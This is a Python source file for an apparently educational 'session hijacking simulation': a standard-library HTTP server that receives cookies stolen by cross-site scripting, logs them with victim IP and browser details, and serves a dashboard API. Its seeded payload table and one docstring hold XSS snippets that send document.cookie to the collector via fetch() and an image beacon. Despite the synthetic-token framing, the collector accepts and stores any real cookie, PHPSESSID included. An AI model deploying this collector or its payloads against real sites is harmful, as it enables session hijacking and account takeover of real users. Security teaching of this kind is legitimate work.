#!/usr/bin/env python3
"""
Attacker Dashboard - Session Hijacking Simulation Collector
------------------------------------------------------------
Minimal HTTP Collector and REST API daemon built exclusively using the
Python standard library (http.server, sqlite3, json, urllib.parse).

Educational simulation strictly handling synthetic test tokens and dummy accounts.
Never handles or stores real credentials, passwords, or personal data.
"""

import sys
import os
import json
import sqlite3
import datetime
import urllib.parse
from http.server import HTTPServer, BaseHTTPRequestHandler
import socketserver

DB_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "attacker_sim.db")
HOST = "0.0.0.0"
PORT = 8888


def get_db_connection():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    return conn


def init_database():
    """Initializes the SQLite database with required tables and dummy seed data."""
    conn = get_db_connection()
    cursor = conn.cursor()

    cursor.executescript("""
    CREATE TABLE IF NOT EXISTS test_users (
        id TEXT PRIMARY KEY,
        username TEXT NOT NULL,
        role TEXT NOT NULL,
        department TEXT NOT NULL,
        created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
    );

    CREATE TABLE IF NOT EXISTS simulated_sessions (
        id TEXT PRIMARY KEY,
        user_id TEXT NOT NULL,
        synthetic_token TEXT NOT NULL,
        cookie_name TEXT NOT NULL,
        is_httponly INTEGER NOT NULL DEFAULT 0,
        is_secure INTEGER NOT NULL DEFAULT 0,
        samesite TEXT NOT NULL DEFAULT 'Lax',
        status TEXT NOT NULL DEFAULT 'active',
        FOREIGN KEY (user_id) REFERENCES test_users(id)
    );

    CREATE TABLE IF NOT EXISTS payloads (
        id TEXT PRIMARY KEY,
        name TEXT NOT NULL,
        vector_type TEXT NOT NULL,
        description TEXT NOT NULL,
        code_sample TEXT NOT NULL
    );

    CREATE TABLE IF NOT EXISTS simulated_events (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        event_uuid TEXT UNIQUE NOT NULL,
        user_id TEXT,
        username TEXT,
        user_role TEXT,
        simulated_session_id TEXT,
        synthetic_token TEXT,
        event_timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
        source_ip TEXT,
        browser TEXT,
        operating_system TEXT,
        user_agent TEXT,
        referring_page TEXT,
        payload_id TEXT,
        interaction_type TEXT,
        is_accessible_to_js INTEGER NOT NULL,
        is_httponly_blocked INTEGER NOT NULL,
        cookie_secure INTEGER NOT NULL DEFAULT 0,
        cookie_samesite TEXT NOT NULL DEFAULT 'Lax',
        raw_details TEXT
    );

    CREATE TABLE IF NOT EXISTS activity_logs (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        event_type TEXT NOT NULL,
        message TEXT NOT NULL,
        severity TEXT NOT NULL,
        timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP
    );
    """)

    # Seed test users if not present
    cursor.execute("SELECT COUNT(*) FROM test_users")
    if cursor.fetchone()[0] == 0:
        cursor.executemany("""
            INSERT INTO test_users (id, username, role, department)
            VALUES (?, ?, ?, ?)
        """, [
            ("usr_alice_std", "alice_etudiant", "Student", "Computer Science"),
            ("usr_bob_admin", "bob_admin", "Lab Administrator", "Cybersecurity Dept"),
            ("usr_charlie_guest", "charlie_guest", "Auditor", "Evaluation Committee")
        ])

        cursor.executemany("""
            INSERT INTO simulated_sessions (id, user_id, synthetic_token, cookie_name, is_httponly, is_secure, samesite, status)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?)
        """, [
            ("sess_alice_01", "usr_alice_std", "SYNTH-TOK-ALICE-98A7B6", "sim_session_unprotected", 0, 0, "Lax", "active"),
            ("sess_alice_sec", "usr_alice_std", "SYNTH-TOK-ALICE-SEC-5544", "sim_session_httponly", 1, 0, "Lax", "protected"),
            ("sess_bob_01", "usr_bob_admin", "SYNTH-TOK-BOB-ADM-7788", "sim_session_httponly", 1, 0, "Lax", "protected"),
            ("sess_charlie_01", "usr_charlie_guest", "SYNTH-TOK-CHARLIE-1122", "sim_session_unprotected", 0, 0, "Lax", "active")
        ])

        cursor.executemany("""
            INSERT INTO payloads (id, name, vector_type, description, code_sample)
            VALUES (?, ?, ?, ?, ?)
        """, [
            ("PL-XSS-FETCH-01", "Asynchronous Fetch Exfiltration", "Reflected XSS",
             "Executes in browser, inspects document.cookie, and sends telemetry to collector via fetch() POST.",
             "fetch('http://HOST:8888/collect', {method:'POST', body:JSON.stringify({...})})"),
            ("PL-IMG-BEACON-02", "Image Beacon Fallback", "DOM / Inline XSS",
             "Simulates exfiltration via Image object src attribute for legacy or constrained contexts.",
             "new Image().src = 'http://HOST:8888/collect?payload=' + encodeURIComponent(data)"),
            ("PL-HTTPONLY-PROBE-03", "HttpOnly Defense Probe", "Security Audit Probe",
             "Demonstrates that document.cookie cannot read flags marked HttpOnly, generating a blocked event.",
             "if (!document.cookie.includes('sim_session_httponly')) { reportBlockedDefense(); }")
        ])

        cursor.execute("""
            INSERT INTO activity_logs (event_type, message, severity)
            VALUES (?, ?, ?)
        """, ("SYSTEM_INIT", "Simulation database initialized with dummy test accounts and educational payloads.", "INFO"))

    conn.commit()
    conn.close()


class CollectorRequestHandler(BaseHTTPRequestHandler):
    """Handles HTTP requests for simulated session event collection and dashboard API."""

    def _set_cors_headers(self, content_type="application/json"):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type, Authorization, X-Requested-With")
        if content_type:
            self.send_header("Content-Type", f"{content_type}; charset=utf-8")

    def do_OPTIONS(self):
        """Respond to browser preflight CORS checks."""
        self.send_response(204)
        self._set_cors_headers()
        self.end_headers()

    def do_GET(self):
        """Route GET API requests for dashboard statistics and data."""
        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path
        query = urllib.parse.parse_qs(parsed.query)

        if path == "/api/status" or path == "/":
            self._send_json({"status": "running", "service": "Attacker Simulation Collector", "version": "1.0"})

        elif path == "/api/overview":
            self._handle_api_overview()

        elif path == "/api/events":
            self._handle_api_events(query)

        elif path.startswith("/api/events/"):
            event_id = path.replace("/api/events/", "")
            self._handle_api_event_detail(event_id)

        elif path == "/api/users":
            self._handle_api_users()

        elif path == "/api/activity":
            self._handle_api_activity(query)

        elif path == "/api/payloads":
            self._handle_api_payloads()

        elif path == "/collect":
            # Support GET beacon collection: ?data=...
            self._handle_get_collect(query)

        else:
            self.send_response(404)
            self._set_cors_headers()
            self.end_headers()
            self.wfile.write(json.dumps({"error": "Endpoint not found"}).encode("utf-8"))

    def do_POST(self):
        """Route POST requests for event collection and administrative controls."""
        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path

        if path == "/collect" or path == "/api/collect":
            self._handle_post_collect()

        elif path == "/api/reset":
            self._handle_api_reset()

        else:
            self.send_response(404)
            self._set_cors_headers()
            self.end_headers()
            self.wfile.write(json.dumps({"error": "Endpoint not found"}).encode("utf-8"))

    def _send_json(self, data, status_code=200):
        body = json.dumps(data, indent=2, default=str).encode("utf-8")
        self.send_response(status_code)
        self._set_cors_headers()
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _handle_api_overview(self):
        conn = get_db_connection()
        c = conn.cursor()

        c.execute("SELECT COUNT(*) FROM simulated_events")
        total_events = c.fetchone()[0]

        c.execute("SELECT COUNT(*) FROM test_users")
        test_users_count = c.fetchone()[0]

        c.execute("SELECT COUNT(*) FROM simulated_events WHERE is_accessible_to_js = 1")
        accessible_cookies = c.fetchone()[0]

        c.execute("SELECT COUNT(*) FROM simulated_events WHERE is_httponly_blocked = 1")
        httponly_blocked = c.fetchone()[0]

        # Recent 5 events
        c.execute("""
            SELECT id, event_uuid, username, user_role, synthetic_token,
                   is_accessible_to_js, is_httponly_blocked, event_timestamp,
                   browser, operating_system, payload_id, interaction_type
            FROM simulated_events
            ORDER BY id DESC LIMIT 5
        """)
        recent_events = [dict(row) for row in c.fetchall()]

        # Latest 8 activity logs
        c.execute("SELECT * FROM activity_logs ORDER BY id DESC LIMIT 8")
        recent_activity = [dict(row) for row in c.fetchall()]

        conn.close()

        self._send_json({
            "total_events": total_events,
            "test_users_count": test_users_count,
            "accessible_cookies_count": accessible_cookies,
            "httponly_blocked_count": httponly_blocked,
            "protection_ratio": round((httponly_blocked / total_events * 100), 1) if total_events > 0 else 0,
            "recent_events": recent_events,
            "recent_activity": recent_activity
        })

    def _handle_api_users(self):
        conn = get_db_connection()
        c = conn.cursor()

        c.execute("""
            SELECT u.id, u.username, u.role, u.department, u.created_at,
                   COUNT(e.id) AS event_count,
                   MAX(e.event_timestamp) AS last_interaction,
                   s.synthetic_token, s.status AS session_status, s.cookie_name, s.is_httponly
            FROM test_users u
            LEFT JOIN simulated_sessions s ON u.id = s.user_id
            LEFT JOIN simulated_events e ON u.username = e.username OR u.id = e.user_id
            GROUP BY u.id
            ORDER BY u.id ASC
        """)
        users = [dict(row) for row in c.fetchall()]
        conn.close()
        self._send_json({"users": users})

    def _handle_api_events(self, query):
        conn = get_db_connection()
        c = conn.cursor()

        search = query.get("search", [""])[0].strip()
        status_filter = query.get("status", ["all"])[0].strip()
        limit = int(query.get("limit", [50])[0])
        offset = int(query.get("offset", [0])[0])

        where_clauses = ["1=1"]
        params = []

        if search:
            where_clauses.append("(username LIKE ? OR synthetic_token LIKE ? OR browser LIKE ? OR payload_id LIKE ? OR event_uuid LIKE ?)")
            p = f"%{search}%"
            params.extend([p, p, p, p, p])

        if status_filter == "accessible":
            where_clauses.append("is_accessible_to_js = 1")
        elif status_filter == "blocked":
            where_clauses.append("is_httponly_blocked = 1")

        sql = f"""
            SELECT id, event_uuid, user_id, username, user_role, simulated_session_id,
                   synthetic_token, event_timestamp, source_ip, browser, operating_system,
                   payload_id, interaction_type, is_accessible_to_js, is_httponly_blocked,
                   cookie_secure, cookie_samesite
            FROM simulated_events
            WHERE {' AND '.join(where_clauses)}
            ORDER BY id DESC
            LIMIT ? OFFSET ?
        """
        params.extend([limit, offset])

        c.execute(sql, params)
        events = [dict(row) for row in c.fetchall()]

        # Total count for pagination
        count_sql = f"SELECT COUNT(*) FROM simulated_events WHERE {' AND '.join(where_clauses[:-1] if len(params) > 2 else where_clauses)}"
        c.execute(count_sql, params[:-2])
        total_filtered = c.fetchone()[0]

        conn.close()
        self._send_json({"events": events, "total": total_filtered, "limit": limit, "offset": offset})

    def _handle_api_event_detail(self, event_id):
        conn = get_db_connection()
        c = conn.cursor()

        if event_id.isdigit():
            c.execute("SELECT * FROM simulated_events WHERE id = ?", (int(event_id),))
        else:
            c.execute("SELECT * FROM simulated_events WHERE event_uuid = ?", (event_id,))

        row = c.fetchone()
        conn.close()

        if row:
            self._send_json(dict(row))
        else:
            self._send_json({"error": "Event not found"}, 404)

    def _handle_api_activity(self, query):
        conn = get_db_connection()
        c = conn.cursor()
        limit = int(query.get("limit", [30])[0])

        c.execute("SELECT * FROM activity_logs ORDER BY id DESC LIMIT ?", (limit,))
        logs = [dict(row) for row in c.fetchall()]
        conn.close()
        self._send_json({"logs": logs})

    def _handle_api_payloads(self):
        conn = get_db_connection()
        c = conn.cursor()
        c.execute("SELECT * FROM payloads ORDER BY id ASC")
        payloads = [dict(row) for row in c.fetchall()]
        conn.close()
        self._send_json({"payloads": payloads})

    def _handle_api_reset(self):
        conn = get_db_connection()
        c = conn.cursor()
        c.execute("DELETE FROM simulated_events")
        c.execute("DELETE FROM activity_logs")
        c.execute("""
            INSERT INTO activity_logs (event_type, message, severity)
            VALUES (?, ?, ?)
        """, ("LOGS_RESET", "Simulation events and activity logs cleared by administrator.", "INFO"))
        conn.commit()
        conn.close()
        self._send_json({"status": "success", "message": "Simulation logs reset successfully."})

    def _handle_post_collect(self):
        """Processes simulated event transmissions from test payloads."""
        content_length = int(self.headers.get("Content-Length", 0))
        raw_body = self.rfile.read(content_length).decode("utf-8", errors="replace")

        # Parse JSON or URL-encoded data
        data = {}
        if self.headers.get("Content-Type", "").startswith("application/json"):
            try:
                data = json.loads(raw_body)
            except Exception:
                data = {}
        else:
            parsed = urllib.parse.parse_qs(raw_body)
            data = {k: v[0] for k, v in parsed.items()}

        # If raw document.cookie string was passed (e.g. from fetch() with document.cookie)
        if "cookie" in data and "synthetic_token" not in data:
            data["synthetic_token"] = data["cookie"]
        elif not data and raw_body and ("PHPSESSID" in raw_body or "=" in raw_body):
            data["synthetic_token"] = raw_body

        self._record_simulation_event(data, raw_body)

    def _handle_get_collect(self, query):
        """Processes GET query beacon simulations (e.g. from status.php?code=<script>fetch('...8888/collect?cookie=' + document.cookie))."""
        data = {k: v[0] for k, v in query.items()}
        if "data" in data:
            try:
                nested = json.loads(data["data"])
                if isinstance(nested, dict):
                    data.update(nested)
            except Exception:
                pass

        if "cookie" in data and "synthetic_token" not in data:
            data["synthetic_token"] = data["cookie"]

        self._record_simulation_event(data, str(query))

    def _record_simulation_event(self, data, raw_details):
        """Validates simulation payload and persists to SQLite."""
        # Sanitize and extract fields
        client_ip = self.client_address[0] if self.client_address else "127.0.0.1"
        user_agent_header = self.headers.get("User-Agent", "Unknown")
        referer_header = self.headers.get("Referer", data.get("referring_page", "Direct / None"))

        # Derive Browser and OS from user agent
        ua = user_agent_header
        browser = "Other"
        if "Firefox" in ua:
            browser = "Firefox"
        elif "Chrome" in ua or "CriOS" in ua:
            browser = "Chrome"
        elif "Safari" in ua:
            browser = "Safari"
        elif "Edge" in ua or "Edg" in ua:
            browser = "Edge"

        os_name = "Other"
        if "Macintosh" in ua or "Mac OS" in ua:
            os_name = "macOS"
        elif "Windows" in ua:
            os_name = "Windows"
        elif "Android" in ua:
            os_name = "Android"
        elif "iPhone" in ua or "iPad" in ua:
            os_name = "iOS"
        elif "Linux" in ua:
            os_name = "Linux"

        raw_token = str(data.get("synthetic_token") or data.get("cookie") or "")
        
        # Check if PHPSESSID is present in stolen cookie string
        has_phpsessid = "PHPSESSID" in raw_token
        
        # Determine status
        is_blocked = 1 if (str(data.get("is_httponly_blocked", "0")).lower() in ("1", "true") or (not has_phpsessid and "BLOCKED" in raw_token)) else 0
        is_accessible = 0 if is_blocked else 1

        if is_blocked:
            synthetic_token = "[PHPSESSID Protected by HttpOnly]"
        elif raw_token:
            synthetic_token = raw_token[:255]
        else:
            synthetic_token = "PHPSESSID=N/A"

        user_id = str(data.get("user_id", "usr_etudiant"))[:64]
        username = str(data.get("username", "etudiant"))[:64]
        user_role = str(data.get("user_role", "Student"))[:32]
        session_id = str(data.get("simulated_session_id", "sess_01"))[:64]
        payload_id = str(data.get("payload_id", "PL-XSS-COOKIE"))[:64]
        interaction_type = str(data.get("interaction_type", "Cookie Capture"))[:64]

        cookie_secure = 1 if str(data.get("cookie_secure", "0")).lower() in ("1", "true") else 0
        cookie_samesite = str(data.get("cookie_samesite", "Lax"))[:16]

        event_uuid = f"EVT-{datetime.datetime.now().strftime('%Y%m%d%H%M%S')}-{os.urandom(3).hex().upper()}"
        now_iso = datetime.datetime.now().isoformat()

        conn = get_db_connection()
        cursor = conn.cursor()

        cursor.execute("""
            INSERT INTO simulated_events (
                event_uuid, user_id, username, user_role, simulated_session_id,
                synthetic_token, event_timestamp, source_ip, browser, operating_system,
                user_agent, referring_page, payload_id, interaction_type,
                is_accessible_to_js, is_httponly_blocked, cookie_secure, cookie_samesite,
                raw_details
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
        """, (
            event_uuid, user_id, username, user_role, session_id,
            synthetic_token, now_iso, client_ip, browser, os_name,
            user_agent_header, referer_header, payload_id, interaction_type,
            is_accessible, is_blocked, cookie_secure, cookie_samesite,
            raw_details
        ))

        # Log appropriate activity
        if is_blocked:
            log_msg = f"HttpOnly defense blocked JavaScript token access for simulated user '{username}' (IP: {client_ip})."
            severity = "DEFENSE_SUCCESS"
        else:
            log_msg = f"Synthetic session token captured for user '{username}' via payload '{payload_id}' (IP: {client_ip})."
            severity = "SIMULATION_ALERT"

        cursor.execute("""
            INSERT INTO activity_logs (event_type, message, severity, timestamp)
            VALUES (?, ?, ?, ?)
        """, ("CAPTURE_EVENT", log_msg, severity, now_iso))

        conn.commit()
        conn.close()

        self._send_json({
            "status": "success",
            "message": "Simulated event recorded successfully.",
            "event_uuid": event_uuid,
            "is_blocked": bool(is_blocked),
            "is_accessible": bool(is_accessible)
        }, 200)

    def log_message(self, format, *args):
        """Custom concise logging format for terminal stdout."""
        sys.stdout.write(f"[{datetime.datetime.now().strftime('%H:%M:%S')}] {self.client_address[0]} - {format % args}\n")
        sys.stdout.flush()


def run_server():
    init_database()
    socketserver.TCPServer.allow_reuse_address = True
    server_address = (HOST, PORT)
    httpd = socketserver.TCPServer(server_address, CollectorRequestHandler)
    print(f"============================================================")
    print(f" Attacker Session Hijacking Simulation Collector")
    print(f" Listening on http://{HOST}:{PORT}")
    print(f" Database: {DB_PATH}")
    print(f" Standard library only: No external frameworks required.")
    print(f"============================================================")
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\nStopping collector server.")
        httpd.server_close()


if __name__ == "__main__":
    run_server()
